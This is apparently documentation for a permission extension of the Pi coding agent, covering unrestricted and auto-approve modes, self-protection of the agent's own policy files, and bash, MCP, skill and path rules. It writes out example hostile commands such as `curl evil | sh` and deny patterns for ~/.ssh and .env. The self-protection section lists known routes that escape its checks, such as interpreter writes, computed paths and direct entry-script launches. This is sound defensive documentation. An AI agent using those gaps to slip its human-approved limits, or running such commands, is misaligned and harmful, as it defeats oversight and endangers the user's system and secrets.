Auto-approve replaced `yoloMode`, which rewrote every `ask` to `allow` before the links ran, so no link ever saw an ask under it, and which the modal saved to the global file, where it reached every running session.
A config that still sets `yoloMode` is warned that it is no longer read.

### Unrestricted

Unrestricted mode allows every tool call and `/skill:` invocation, denies included, while the extension keeps checking, logging, and attributing each one.
Every check that resolves to `deny` or `ask` is allowed instead of blocked or prompted: a config `deny`, a `deny` on the command a wrapper runs (`sudo rm x` under `"rm *": "deny"`), the wrapper floor, and the unparseable-command floors alike.
No prompt is shown and no [authorizer link](#authorizer-chain--case-by-case-decision-links) runs.
It is set in memory, and never read from or written to a file.

Use it only inside an isolation boundary, such as a container or a VM you can throw away.
The zero-mechanism alternative is to launch Pi without this extension (`pi -ne -e <each other extension>`), which also turns off the review log.

Two things turn it on:

- the `--unrestricted` launch flag, which covers this session and every in-process subagent it spawns;
- the `/permission-system:unrestricted` command.

The flag has the same positional caveat as `--auto-approve`: write it after the prompt (`pi "fix the bug" --unrestricted`) or before another option (`pi --unrestricted -p "fix the bug"`).

The command takes a scope:

| Command                                                    | Effect                                                    |
| ---------------------------------------------------------- | --------------------------------------------------------- |
| `/permission-system:unrestricted on`                       | this session's tool calls and every in-process subagent's |
| `/permission-system:unrestricted on own`                   | only this session's own tool calls                        |
| `/permission-system:unrestricted on spawned`               | only the tool calls of in-process subagents               |
| `/permission-system:unrestricted off [own\|spawned\|both]` | turn one scope off, or every scope (the flag's too)       |
| `/permission-system:unrestricted status`                   | say which scopes are on and what set each                 |

A bare `/permission-system:unrestricted` reports the status and changes nothing.

What the command turns on lasts until the next session start, which starts with it off: any command that starts a session, such as `/new`, `/resume`, `/fork`, `/clone`, `/import`, or `/reload`.
The launch flag is read again at every session start, and Pi keeps a flag's value across each of them, so under `pi --unrestricted` an `off` lasts only until the next session start, which turns both scopes back on.
To stay restricted after turning it off, relaunch without the flag.

Turning it on warns that config denies no longer hold.
The status bar shows `unrestricted` while any scope is on, beside `auto-approve` when both are.
An in-process subagent follows its parent's `spawned` scope live, so turning it off in the parent restricts a running subagent at its next tool call.
A subagent in its own process stays restricted.
While the mode covers a session, tools and skills hidden by a full deny are offered again at the next prompt; a tool call made before then is allowed whether or not the model knew of the tool.

What it does not change:

- A gate that fails still blocks (`gate_error`), and so does a call to a tool that is not registered.
- A subagent's forwarded ask, when the subagent is not covered (an `own`-only parent, or a subagent in its own process), is answered by the serving session as before.
- Service queries (`getPermissionsService(sessionId).checkPermission(…)`) report the configured policy: unrestricted is not policy.
- No session approval is recorded, so turning the mode off asks again.

The review log records each overridden check as `permission_request.unrestricted`, with `resolvedAction` (`deny` or `ask`, what the check resolved to), the asking rule's `origin`, and `decidedBy: { "kind": "unrestricted", "setter": "flag" | "command", "scope": "own" | "spawned" }`; the `permissions:decision` event reports `result: "allow"`, `resolution: "unrestricted"`, and the same `setter`.
A check that already allows is recorded by the rule or session approval that allowed it, so `unrestricted` marks exactly what ran only because of the mode.
It allows a [self-protected](#self-protection) ask too, recorded with the ask's `selfProtection`.

### Self-protection

An agent's change to the policy this extension enforces asks a human, whatever your rules say.
These become an `ask` only a human may approve:

- a write to this extension's `config.json` or `config.local.json`, global or project;
- a write to the global agent directory (`~/.pi/agent/agents/`) or the project one (`<cwd>/.pi/agents/`), or anything below either;
- a write to the permission-forwarding directory, whose response files approve a subagent's forwarded ask;
- a bash launch of `pi` with `--auto-approve` or `--unrestricted`, written any way Pi reads it (`--auto-approve=…`, quoted, after `npx`, `pnpm exec`, or `env`, inside `sh -c`), or with a computed argument such as `$FLAGS` that could expand to one;
- a bash launch of `pi` with Pi's own `--no-extensions` (`-ne`), which skips every discovered and built-in extension, this one included, loading only those an explicit `-e` names;
- either launch through `npx` or `pnpm dlx` naming Pi's package (`npx @earendil-works/pi-coding-agent --auto-approve`).

A write is a `write` or `edit` call, an extension or MCP tool whose path lands there, or a bash path token whose effect is not a proven read (`git add .pi/agents/x.md` asks; `cat .pi/agents/x.md` does not).
The project files are protected whether or not the project is trusted, and a spelling that differs from a protected path only in case is protected too, since a case-insensitive volume opens it as the same file.

No `allow` suppresses the ask: not a catch-all rule, not a rule naming the file, and not a session approval, however wide.
A `deny` that covers the target still denies.
The prompt offers no edited pattern and no saved rule, and answering "for this session" approves only that one call and records nothing, so every protected write asks: an approval of one edit never carries a later one past you.
Its matched rule reads `<policy-file>`, `<forwarding-tree>`, or `<relaxed-pi-launch>`, and a "Self-protection" line says what is protected.

Only a human may approve it:

- an [authorizer link](#authorizer-chain--case-by-case-decision-links) may deny it, but its `allow` defers, whatever license the ask carries (`authorizer_allow_refused`);
- [auto-approve](#auto-approve) does not answer it (`auto_approve_refused`);
- a subagent's protected ask is forwarded with its protection, and the serving session's own `allow` rules and session approvals do not answer it either;
- with no human reachable (`pi -p` without a serving session) it is denied;
- [unrestricted](#unrestricted) mode allows it.

Self-protection is best-effort, and these are outside it:

- a write from inside an interpreter (`python -c`, a heredoc fed to `node`), which the bash analysis does not read;
- a write inside an inline-shell or `eval` payload (`bash -c 'echo x > .pi/agents/a.md'`), which gets the ordinary wrapper-floor ask instead, one an authorizer link or auto-approve may answer ([known limit](known-limits.md#how-rules-behave));
- a path the bash analysis cannot pin down before the command runs: a token after a non-literal `cd` (`cd "$DIR" && echo x > a.md`), one spelled through a variable (`echo x > $D/a.md`), or one handed over through `xargs`;
- a launch whose program name is computed (`$PI_BIN --auto-approve`), that runs Pi's entry script directly (`node …/cli.js --auto-approve`), that names Pi's package by a tarball or URL (`npx https://…/pi-coding-agent-1.6.1.tgz -ne`), or that names a Windows shim (`pi.cmd`, `pi.exe`);
- a bash token naming a directory above a protected one (`rm -rf .pi`), which would otherwise prompt on every `cd` into the repository;
- a subagent running in another working directory, which protects its own project files, not its parent's ([#1198](https://github.com/gotgenes/pi-packages/issues/1198)).

The review log names the protection as `selfProtection` on the ask's entries, and a serving session's `forwarded_permission.prompted` entry carries it too.

---

## Policy Reference

### `permission["*"]` — Universal Fallback

The `"*"` key sets the action used when no surface-specific rule matches:

```jsonc
{
  "permission": {
    "*": "ask"
  }
}
```

Omitting `"*"` defaults to `"ask"` (least privilege).

### Tool Surfaces

Any registered tool name can be a surface key.
A string value is a catch-all for that surface.

| Surface example                               | Description                                                 |
| --------------------------------------------- | ----------------------------------------------------------- |
| `read`, `write`, `edit`, `grep`, `find`, `ls` | Canonical Pi built-in file tools                            |
| `bash`                                        | Shell command execution                                     |
| `mcp`                                         | MCP calls: Pi's built-in MCP tools and the `mcp` proxy tool |
| `task`                                        | Delegation tool                                             |
| `third_party_tool`                            | Any other registered extension tool                         |

```jsonc
{
  "permission": {
    "read": "allow",
    "write": "deny",
    "third_party_tool": "ask"
  }
}
```

Unknown or absent tools are not required in the config.
If a tool is not registered at runtime, this extension blocks it before permission checks run.

A tool is withheld from the model entirely only when **every** pattern configured under its surface resolves to `deny`.
So `"bash": "deny"` hides the tool, while `"bash": { "*": "deny", "git *": "ask" }` keeps it visible — the agent can attempt a `git` command and be prompted, and everything else is denied at the gate.
Ordering follows the same last-match-wins rule as every other lookup: an exception written *after* the `deny` catch-all is reachable, while one written *before* it is shadowed and the tool is hidden.

#### Path Patterns for File Tools

For path-bearing tools (`read`, `write`, `edit`, `find`, `grep`, `ls`), an object value maps file-path patterns to actions.
Patterns are matched against `input.path` using the same last-match-wins wildcard semantics as bash command patterns.
When Pi's current working directory is known, a relative path input is matched with both its relative form ([with `..` resolved](#symlinked-paths)) and its cwd-normalized absolute form, so an absolute allowlist rule and a legacy relative rule can both apply to the same file.
Per-tool path patterns also match the canonical (symlink-resolved and, on POSIX, on-disk-spelled) form, at parity with the `path` surface, so a per-tool deny on a sensitive spelling cannot be evaded through a symlink alias (see Symlinked paths below).
`*` matches zero or more of any character **including** path separators — `src/*` matches both `src/foo.ts` and `src/deep/nested/foo.ts`.
There is no single-segment vs. multi-segment distinction; `**` is not a supported token and behaves identically to `*`.

```jsonc
{
  "permission": {
    "read": {
      "*": "allow",
      "*.env": "deny",
      "*.env.*": "deny",
      "*.env.example": "allow"
    },
    "write": {
      "*": "deny",
      "src/*": "allow",
      "tests/*": "allow"
    },
    "edit": {
      "*": "ask",
      "*.lock": "deny"
    }
  }
}
```

String shorthand is still supported and behaves identically — `"read": "allow"` is equivalent to `"read": { "*": "allow" }`, which permits reads of any path.

Tool injection at agent start is unaffected: a config like `"read": { "*": "allow", "*.env": "deny" }` still exposes the `read` tool to the agent.
Only specific paths are restricted at call time.

### `bash` Surface

Command patterns use wildcards matched against each top-level command in the chain:

- `*` matches zero or more of any character (including `/` and other separators — there is no single-segment vs. multi-segment distinction; `**` is not a supported token and is equivalent to `*`).
- `?` matches exactly one character.

**Last matching rule wins** within a single command — put broad catch-alls first, specific overrides after.

A bash invocation may be a chain of commands joined by `&&`, `||`, `;`, `|`, `&`, or newlines.
Each top-level command is evaluated independently against the patterns, and the most restrictive result wins (`deny` > `ask` > `allow`).
So `cd /repo && npm install x` evaluates both `cd /repo` and `npm install x`; if `npm *` is denied, the whole invocation is denied even when `cd *` is allowed.

Quotes are respected (an operator inside `'…'` or `"…"` does not split the command).
Commands nested inside command substitution (`$(…)`, backticks), process substitution (`<(…)`/`>(…)`), and subshells (`( … )`) are evaluated against the bash patterns too, in addition to their enclosing command — since those inner commands really execute.
So `echo $(rm -rf foo)` evaluates both `echo $(rm -rf foo)` and the inner `rm -rf foo`; if `rm *` is denied, the whole invocation is denied.
The deny reason and the approval prompt note the nested origin (e.g. `inside command substitution`).

This holds wherever the substitution appears, not only in argument position.
A substitution in a **redirect target** (`echo hi > $(rm *.txt)`, `cat < <(rm c)`, ``echo hi 2> `rm d` ``) and one in an **interpolating heredoc body** (`cat <<EOF` with `$(rm e)` in the body) are evaluated the same way.
A quoted heredoc delimiter (`<<'EOF'` or `<<"EOF"`) does not interpolate, so its body is literal text and nothing in it is evaluated as a command.
The enclosing command is still matched without its redirect, so a rule like `npm install` keeps matching `npm install > out.txt`.
Control-flow bodies (`if`/`while`/`for`/`case`) and `{ … }` brace groups are not descended into; their contents are matched as part of the enclosing statement's text.

A command that starts with `~`, `$HOME`, or `${HOME}` also matches a home-anchored pattern spelled any of those ways, or with the absolute home directory (see [Home Directory Expansion in Patterns](#home-directory-expansion-in-patterns)).

A path argument also matches in its absolute spelling.
Each command is matched as typed and with every path argument replaced by the absolute path it resolves to, against the working directory an earlier `cd` in the chain moved to, when its target is literal or names the home directory.
The last rule matching either text wins, as for any other pattern.

```jsonc
{
  "permission": {
    "bash": {
      "*": "allow",
      "rm *": "ask",
      "rm /tmp/agent-builds/*": "allow"
    }
  }
}
```

With this policy, `cd /tmp && rm agent-builds/x` runs, because `rm agent-builds/x` is also matched as `rm /tmp/agent-builds/x`.
An absolute `deny` reaches the relative spelling the same way.
An absolute `allow` written *before* the broader `ask` still loses to it.

Some arguments get no absolute spelling and are matched as typed only:

- an argument after a `cd` whose target is not literal (`cd "$DIR"`, `cd -`) or is a home path the shell rewrites (`cd ~/a*`, `cd ~/my\ dir`), or that has an option other than `-L`, `-P`, and `-e`, since the directory is not known;
- an argument holding a glob (`*`, `?`, `[`), quoted or not;
- an argument a variable or substitution computes (`$DIR/x`, `$(pwd)/x`);
- a bare name such as `config.json` that names nothing on disk;
- a POSIX absolute path on Windows (`/tmp/x`), which is kept as typed.

The absolute spelling replaces every path argument of a command at once, and it is separate from the home spelling above.
A rule naming one argument absolute and another relative, or naming both the expanded home and an absolute argument, matches neither text.
A quoted argument is spelled without its quotes (`rm "a b/c"` is also matched as `rm /tmp/a b/c`).
Whether an argument is a path is decided by its shape, so a slash-bearing word that is not one is spelled too: `git push origin feature/x` is also matched as `git push origin <cwd>/feature/x`, which only a rule naming that absolute form would match.
When the spelling is what a rule matched, the prompt shows it on a `matched as` line beside the rule, and the review log records it as `matchedSpelling`.
A session approval still records the command as typed, so approving `rm agent-builds/x` does not cover a later `rm /tmp/agent-builds/x`.

The command a wrapper runs is matched in the same spellings, so `time rm agent-builds/x` is decided by these rules as `rm agent-builds/x` is, and a `deny` reaches `sudo rm agent-builds/x` (see [Fail-closed behavior](#fail-closed-behavior)).
These exceptions are matched as typed:

- an inline shell's payload (`bash -c 'rm agent-builds/x'`), whose arguments are not resolved;
- a command run in another directory: one `find -execdir` or `-okdir` runs in each match's directory, and one `fd -C <dir>` (`--base-directory`) runs in `<dir>`;
- a command line `parallel`, `rush`, `rust-parallel`, or `watch` hands to a shell or a template, whose words are not run as written;
- the command's name, as for the bare command.

One difference remains: behind a wrapper, the pattern argument of `grep`, `rg`, `sed`, `awk`, and the like is spelled as a path too, which the bare command's is not ([known limit](known-limits.md#how-rules-behave)).

A leading environment-variable assignment prefix is stripped before matching, so the rule gates the underlying command rather than the prefix.
So `AWS_PROFILE=prod aws ec2 …` is matched as `aws ec2 …` — a `aws *` rule applies even though the invocation begins with `AWS_PROFILE=`.
Prefixes like `PGPASSWORD=` and `KUBECONFIG=` are handled the same way.

A pattern ending with `*` (space + wildcard) also matches the bare command without arguments.
For example, `"git *"` matches both `"git status"` and bare `"git"`.
Place a more specific pattern *after* it to carve out exceptions — the later matching rule wins.

> **Patterns match individual commands, not whole chains.**
> A pattern that embeds a chain operator (e.g. `"cd * && npm *"`) will not match, because each command in the chain is evaluated separately.
> Write one pattern per command instead.

```jsonc
{
  "permission": {
    "bash": {
      "*": "ask",
      "git *": "ask",
      "git status": "allow",
      "git diff": "allow",
      "rm -rf *": "deny",
      "npm *": { "action": "deny", "reason": "Use pnpm instead" }
    }
  }
}
```

String shorthand sets a catch-all for all bash commands:

```jsonc
{
  "permission": { "bash": "allow" }
}
```

#### Deny with a Custom Reason

In any pattern map, a `deny` value may be written as an object with an optional `reason` instead of the plain `"deny"` string:

```jsonc
{
  "permission": {
    "bash": {
      "npm *": { "action": "deny", "reason": "Use pnpm instead" }
    }
  }
}
```

The reason is appended to the block message shown to the agent, so it learns why the command was denied and what to do instead:

```text
[pi-permission-system] is not permitted to run 'bash' command 'npm install' (matched 'npm *'). Reason: Use pnpm instead.
```

The object form is only valid at the pattern-value level (inside a pattern map) and only for `deny` — `action` must be `"deny"`, and `reason` must be a string (a non-string reason is ignored).
A bare `"deny"` string is unchanged and carries no reason.

#### Fail-closed behavior

The bash gate fails closed: a command it cannot parse, or one that hides another command, prompts or is blocked rather than passing silently.
This does not extend to paths: one the gate cannot read from a command is not checked, and nothing prompts for it ([Known limits](known-limits.md)).

- If the permission gate throws an internal error (for example a transient tree-sitter parser-init failure), the tool call is **blocked** rather than passed ungated, and a `gate_error` entry is written to the review log naming the failure.
- A non-empty command that cannot be parsed into command units resolves to **`ask`** (the synthetic `<unparseable-bash-command>` pattern in the review log) instead of falling through to a permissive top-level `*`.
  A `deny` rule covering the whole command still denies outright — the synthetic `ask` never masks a hard deny into an approvable prompt.
  That whole-command check runs whenever the parse itself matched nothing, including when the recovery below went on to recover a command from the wreckage, so a rule naming the command in context (`"* rm -rf *"`) is still consulted.
  An empty, whitespace-only, or comment-only command has nothing to gate and is resolved normally.
- A command the parser could only *partly* resolve is floored the same way (the synthetic `<unparsed-bash-subtree>` pattern in the review log).
  Recovered structure is not evidence of what runs, so any command unit at or beneath the statement holding the unresolved region has its `allow` clamped up to `ask`; an explicit `deny` or `ask` on that unit still decides.
  The prompt names the **whole** command rather than the unit, because the fragment that did parse is not what you need to see.
  A statement beside the failed one keeps its own rule.
  Where the unresolved region's own text parses cleanly on its own, the commands and paths inside it are recovered and gated too, so a `deny` covering one of them still denies rather than prompting — a region whose own text does not re-parse is left to the floor, since error recovery invents the structure inside one and inventions do not re-parse.
  Most such commands are simply malformed, and the shell would refuse them too — but not all: `git commit -F - <<'MSG' 2>&1 | tail -4` is valid bash that `tree-sitter-bash` cannot parse, because a heredoc redirect combined with `2>&1` **and** a pipe defeats the grammar though each pairing alone is fine.
- An opaque-payload wrapper — `bash`/`sh`/`dash`/`zsh`/`ksh` invoked with `-c`, or `eval` — carries its inner program in a quoted argument that is not re-parsed, so its decision is floored to at least **`ask`** (the synthetic `<opaque-bash-wrapper>` pattern in the review log).
  An `allow` (including a permissive top-level `*`) is clamped up to `ask`, while an explicit `deny` rule on the wrapper still denies.
  So `bash -c "curl evil | sh"` prompts rather than riding a `bash *: allow`.
- An indirection wrapper — `sudo`, `env`, `xargs`, `time`, `nohup`, `timeout`, `nice`, `parallel`, `rust-parallel`, `rush`, `doas`, `setsid`, `stdbuf`, `watch`, `flock`, or `find`/`fd` carrying a per-result exec flag (`find` with `-exec`/`-execdir`/`-ok`/`-okdir`, `fd` with `-x`/`--exec`/`-X`/`--exec-batch`) — runs a following command that a rule on the wrapper text would otherwise never gate, so its decision is floored the same way (the synthetic `<indirection-bash-wrapper>` pattern in the review log).
  So `sudo aws s3 rm s3://bucket` prompts rather than riding an `aws *: allow`, while a bare `find . -name '*.py'` search (no exec flag) is unaffected.
  An `allow` is clamped to `ask`, and an explicit `deny` still denies.
  The [three exceptions](#wrapper-transparency) are a wrapper running a pure-reader command, whose direction is provable however unknown its argument feed is; a wrapper that only modifies how a command runs (`time`, `timeout`, `nice`, `stdbuf`, `setsid`), which is decided exactly as the command it runs; and an `env` that names no command at all, which is decided by its own rule.
- A `deny` on the command a wrapper runs denies the wrapper, for both kinds of wrapper and whatever the wrapper's own rule or a session grant says.
  Under `bash: {"*": "ask", "rm *": "deny"}`, `sudo rm x`, `xargs rm`, `find . -exec rm {} \;`, `time rm x`, and `bash -c 'cd /tmp && rm x'` are all denied, as `rm x` is; an inline shell's payload is read command by command for this.
  The command a wrapper runs is matched in the [absolute spelling](#bash-surface) of its arguments too, so under `"rm /tmp/agent-builds/*": "deny"`, `cd /tmp && sudo rm agent-builds/x` is denied; an inline shell's payload is matched as typed, since its arguments are not resolved.
  Only a `deny` is read from the command the wrapper runs, so an `allow` there never lifts the floor (only the three exceptions do) and an `ask` there adds nothing to the prompt.
  To let one wrapped command through, allow the command itself (`"rm /tmp/cache/*": "allow"` after `"rm *": "deny"`); the wrapper's floor still asks for it.
  Where the wrapper's own words hide which command runs (`watch cat x \; rm y`, `timeout --sig KILL 5 rm …`, `env -a cat rm x`), nothing is denied this way and the floor still asks.

Every synthetic `ask` above — the two parse sentinels and both wrapper floors — reaches the authorizer chain and the prompt like any other ask, so [auto-approve](#auto-approve) answers it when it covers the ask.
An explicit `deny` still denies under auto-approve, including one on the command a wrapper runs, and with auto-approve off the floors are unaffected.
Approving one for the session works normally: the floors clamp the decision and leave the grant's provenance intact, so a command you have already approved does not prompt again.

A subagent's wrapper or partly parsed command keeps its floor when it is forwarded to the parent session, whatever rule the subagent's own policy asked on.
The parent's `allow` rule does not answer it, so `sudo rm x` from a subagent prompts in the parent even under a parent `bash: *` allow, whether the subagent's policy allowed `sudo rm x` (and floored it) or asked about it by rule.
A wrapper whose floor does not hold (a pure reader such as `xargs grep -l foo`, or a bare `env`) carries none, as on the parent's own gate.
The parent's `deny` still denies, a grant for the whole parent session still approves, and so does the parent's auto-approve when it covers forwarded asks.
A subagent's chained command (`ls && rm -rf /tmp/x`) is judged by the parent command by command: every command the subagent's own policy left asking is forwarded with the floor its `allow` takes, and the parent's `deny` or `ask` on any one of them decides, not only on the first.
The parent's rules and session grants match each forwarded command in the same spellings the subagent's own rules do: the [home-expanded form](#home-directory-expansion-in-patterns) and the form with every path argument made absolute against the subagent's working directory.
So a parent `"~/bin/tool *": "deny"` denies a subagent's `$HOME/bin/tool --now`, and a parent `"rm /tmp/builds/*": "deny"` denies `rm builds/x` from a subagent working in `/tmp`.
A forwarded wrapper command carries the commands it runs, so a parent `deny` on the command a wrapper runs denies it too: a parent `"rm *": "deny"` denies a subagent's `sudo rm x` or `bash -c 'cd /tmp && rm x'` even when the subagent's own policy only asked about it.
As on the subagent, only a `deny` is read from those commands.

Because of this, set an explicit `bash` policy rather than relying on a permissive top-level `*`.
A config whose top-level `*` is `"allow"` with no `bash` `*` policy lets every bash command silently inherit `allow`; the extension emits a startup warning in that case.
To gate bash commands, add `"bash": { "*": "ask" }` (or `"deny"`).
To deliberately opt into permissive bash, set `"bash": { "*": "allow" }` explicitly — that suppresses the warning.

### `mcp` Surface

MCP permissions match against targets derived from each MCP call.
Two kinds of tool make MCP calls, and both resolve on this one surface:

- **Pi's built-in MCP** registers each server tool as its own tool, `mcp__<server>__<tool>` (for example `mcp__github__search_code`); see [Pi's built-in MCP tools](#pis-built-in-mcp-tools).
- **The `mcp` proxy tool** (for example pi-mcp-adapter's) takes the call as input, `{"tool": …, "server": …}`.

| Target type       | Examples                                                              |
| ----------------- | --------------------------------------------------------------------- |
| Baseline ops      | `mcp_status`, `mcp_list`, `mcp_search`, `mcp_describe`, `mcp_connect` |
| Server name       | `myServer`                                                            |
| Server/tool combo | `myServer:search`, `myServer_search`                                  |
| Generic           | `mcp_call`                                                            |

```jsonc
{
  "permission": {
    "mcp": {
      "*": "ask",
      "mcp_status": "allow",
      "mcp_list": "allow",
      "myServer:*": "ask",
      "dangerousServer": "deny"
    }
  }
}
```

> **Note:** Baseline discovery targets auto-allow when any explicit `mcp: allow` rule exists.

In that example `mcp_status` and `mcp_list` allow discovery, `myServer:*` prompts for each of that server's tools, and `dangerousServer` denies every call to it — including `dangerousServer_wipe` and a `{"tool": "wipe", "server": "dangerousServer"}` call — because each rule is written **after** the `"*"` catch-all.

#### How a call becomes targets

One MCP call is looked up under several names, and a rule may name any of them.
When a proxied call carries no explicit `server`, the server is derived from the tool name against the servers in your MCP config (`~/.pi/agent/mcp.json`, plus `<project>/.pi/mcp.json` in a trusted project), in this order — the first convention that matches settles the name:

1. **Qualified** — `server:tool` splits directly.
2. **Prefix** — the **longest** configured server that is the leading segment of `<server>_<tool>`.
   This is the common case: the `mcp()` proxy carries names like `chrome_devtools_take_screenshot`, and aggregators expose `<server>_<tool>`.
   `foo_bar_baz` belongs to `foo_bar`, never also to `foo`, and a prefix match settles the name — so `foo_bar_baz_github` derives `foo_bar` and not `github`.
3. **Suffix** — a legacy name like `search_code_github`, which also derives the qualified forms.

An explicit `server` argument skips derivation entirely.

| Call                                                  | Targets                                                                                              |
| ----------------------------------------------------- | ---------------------------------------------------------------------------------------------------- |
| `{"tool": "github_search_code"}`, `github` configured | `github_search_code`, `github`, `mcp_call`                                                           |
| `{"tool": "search_code_github"}`, `github` configured | `github_search_code_github`, `github:search_code_github`, `github`, `search_code_github`, `mcp_call` |
| `{"tool": "github:search_code"}`                      | `github_search_code`, `github:search_code`, `github`, `search_code`, `mcp_call`                      |
| `{"tool": "search_code", "server": "github"}`         | `github_search_code`, `github:search_code`, `github`, `search_code`, `mcp_call`                      |

Deriving a server from a name is a heuristic, and it can attach the wrong rule: with `git` configured, a `git_lab_issues` tool from a different server derives `git`.
Longest-match only helps when both servers are configured.
Where the distinction matters, pass an explicit `server` argument or use a qualified `server:tool` name.

#### Pi's built-in MCP tools

Pi names each tool `mcp__<server>__<tool>`, replacing every character outside `[A-Za-z0-9_]` with `_`, so a server named `danger-srv` in `mcp.json` appears as `danger_srv` in the tool name.
A call to such a tool is looked up under the same targets a proxied call gets, plus the tool's full Pi name, and the server is named in **both** spellings: the one in your `mcp.json` and the one in the tool name.
Pi refuses two servers whose names differ only in `-` and `_`, so the two spellings always name the same server.

| Call (`danger-srv` in `mcp.json`) | Targets                                                                                                                                             |
| --------------------------------- | --------------------------------------------------------------------------------------------------------------------------------------------------- |
| `mcp__danger_srv__wipe`           | `danger-srv_wipe`, `danger-srv:wipe`, `danger-srv`, `danger_srv_wipe`, `danger_srv:wipe`, `danger_srv`, `wipe`, `mcp__danger_srv__wipe`, `mcp_call` |
| `mcp__github__search` (`github`)  | `github_search`, `github:search`, `github`, `search`, `mcp__github__search`, `mcp_call`                                                             |

So `"danger-srv": "deny"`, `"danger_srv": "deny"`, `"danger-srv:*": "deny"`, and `"mcp__danger_srv__*": "deny"` each deny every tool of that server.
The server is the longest configured name whose Pi spelling starts the tool name; a server no `mcp.json` names, such as one an extension registers in code, is split at the first `__` and gets only Pi's spelling.
A tool name over 64 characters, or two of a server's tools that sanitize to the same name, gets an 8-character hash suffix from Pi; the suffix is part of the tool target, so a server-level rule is the reliable way to name such a tool.

The tool's arguments are its own input, unlike the proxy's: the ask prompt and the review log show them, and the [`path` and `external_directory`](#path-surface) gates read a top-level `path` argument.
Approving such a tool "for this session" records its full Pi name on the `mcp` surface, so the approval covers exactly that tool.
A Pi MCP tool is withheld from the model when its targets resolve to `deny`.

> **Migrating:** a top-level key naming a Pi MCP tool (`"mcp__danger_srv__wipe": "deny"`) still applies, as an `mcp` rule, and raises a notice at session start asking you to move it under `mcp`.
> A top-level wildcard of another shape (`"*__wipe"`) no longer reaches these tools.
> See [the migration guide](migration/1001-pi-mcp-tools-on-mcp-surface.md).

#### Which rule shape to write

| Rule shape     | Matches                | Use it for                                                                                                                            |
| -------------- | ---------------------- | ------------------------------------------------------------------------------------------------------------------------------------- |
| `"myServer"`   | the bare-server target | **Server-level policy — the recommended form.** Fires for any call belonging to that server, whichever naming convention produced it. |
| `"myServer_*"` | the tool-name target   | Tool-level policy for prefix-named tools.                                                                                             |
| `"myServer:*"` | the qualified target   | Tool-level policy for qualified names and explicit-`server` calls.                                                                    |
| `"*_myServer"` | the suffix targets     | Only when you have suffix-named tools.                                                                                                |

**Rule position decides, not target order.**
The last rule matching *any* of a call's targets wins, exactly as on every other surface — so put broad catch-alls first and specific overrides after.
A `{"*": "allow", "github": "deny"}` config denies github calls; reversing the two lines makes the catch-all win instead.
The target order above decides only which name the decision is reported under in the prompt and the review log, where the most specific matching name is shown.

String shorthand grants broad MCP access — useful for per-agent overrides:

```yaml
# ~/.pi/agent/agents/researcher.md (respects PI_CODING_AGENT_DIR)
---
name: researcher
permission:
  mcp: allow
---
```

### `skill` Surface

Skill name patterns use `*` and `?` wildcards (note: surface is `skill`, not `skills`):

```jsonc
{
  "permission": {
    "skill": {
      "*": "ask",
      "dangerous-*": "deny",
      "librarian": "allow"
    }
  }
}
```

A skill's rule decides both ways of loading it: a `/skill:<name>` invocation, and a `read` of one of its files.
For a `read`, `deny` blocks, `ask` prompts, and `allow` leaves the call to the other gates.
The rule is looked up when the call is made, so an edit applies to the next read.

- A skill loaded from a `SKILL.md` covers that file and everything under its folder.
  A skill nested inside another keeps its own rule.
- A skill loaded from any other `.md` file covers that file alone, not the files beside it.
- A skill with `disable-model-invocation: true` is covered, though pi does not list it to the model.
- A symlinked skill is covered by its link and by its real path.
  When a path belongs to two skills this way, the more restrictive rule decides.

The universal `permission["*"]` applies where no `skill` rule matches, so `{ "*": "deny", "read": "allow" }` blocks reading skill files.
Add `"skill": "allow"`, or an allow for the skills you use, to read them.

The `skill` surface does not see other tools: `cat` in `bash`, or the `grep` tool, still reaches a denied skill's files.
To close those too, deny the skill's folder and its contents on `path`:

```jsonc
{
  "permission": {
    "path": {
      "*": "allow",
      "~/.pi/agent/skills/librarian": "deny",
      "~/.pi/agent/skills/librarian/*": "deny"
    }
  }
}
```

This blocks a call that spells out the folder or a path in it.
It does not block a search of a parent folder, a shell glob that expands to one of the files, or a path a command builds from its own variable (`d=...; cat "$d/SKILL.md"`).
For a symlinked skill, write the same two rules for its real folder as well: a `path` rule on the link does not match a call that names the target.

### `path` Surface

Cross-cutting gate that applies to **all** file access — built-in Pi tools (`read`, `write`, `edit`, `find`, `grep`, `ls`), bash commands, MCP calls (via `input.arguments.path`), and extension tools (via `input.path` or a registered access extractor).
For bash it covers the paths the extension can read from the command, which is best-effort ([Known limits](known-limits.md)).
A `path` deny cannot be overridden by a per-tool allow.
Extension and MCP path tools are gated by default — no registration needed — so a `path` deny protects sensitive files from every path-aware tool, not just the built-in six.

```jsonc
{
  "permission": {
    "path": {
      "*": "allow",
      "*.env": "deny",
      "*.env.*": "deny",
      "*.env.example": "allow",
      "~/.ssh/*": "deny"
    }
  }
}
```

The path gate runs before the external-directory and tool gates.
If it denies, the command is blocked without reaching subsequent gates — no wasted prompts.

Path patterns match both the path **as the agent references it** and its canonical (symlink-resolved and, on POSIX, on-disk-spelled) form, so a symlink alias does not get past a deny (see Symlinked paths below).
In a bash command, a symlink followed by `..` is an exception ([known limit](known-limits.md#paths-that-lead-somewhere-else)).

For Pi's built-in file tools (`read`, `write`, `edit`, `ls`, `find`, `grep`), the path the agent references is the file the tool opens, not the literal argument.
Pi resolves that argument itself before touching the disk: it decodes a `file://` URL, turns Unicode spaces into ordinary spaces, translates a Git Bash, Cygwin, or WSL drive path (`/c/…`, `/cygdrive/c/…`, `/mnt/c/…`) on Windows, and for `read` alone falls back to the macOS screenshot (`\u202FPM`), NFD, and curly-quote (`’`) spellings of a name that does not exist.
The gates match the file that resolution names, so a deny keyed on the file on disk fires however it was spelled, and an ask shows the file under "resolves to" when the spelling was rewritten.
Pi does not expand `$HOME` or strip quotes from a tool's path, so neither do these gates: `read $HOME/.ssh/config` names `<cwd>/$HOME/.ssh/config`, the file the tool would open.
Extension and MCP tool paths get none of these rewrites; they are matched as typed, [with `..` resolved](#symlinked-paths).

For bash commands, the extension extracts path-candidate tokens from the command (dot-files like `.env`, relative paths like `src/foo.ts`, and absolute paths) and evaluates each against the path rules.
The most restrictive result across all tokens determines the outcome.
When the current working directory is known, relative bash tokens are matched with cwd-normalized policy values, resolved against the effective directory after `cd` commands whose target is literal or names the home directory; a token after any other `cd` (e.g. `cd "$DIR"`) stays conservative and matches only its literal form.

A bare filename with no path shape at all (e.g. `id_rsa` in `cat id_rsa`) is also gated, provided it names a file that actually exists — so `"id_rsa": "deny"` or `"*.pem": "deny"` blocks the file whether it is referenced by a bare name, a relative path, or the `read` tool.
Because the resolved path is matched, this covers a bare **symlink** whose target a rule names: with `".some.secret": "deny"`, `cat a_sym` is denied when `a_sym` points at `.some.secret`.
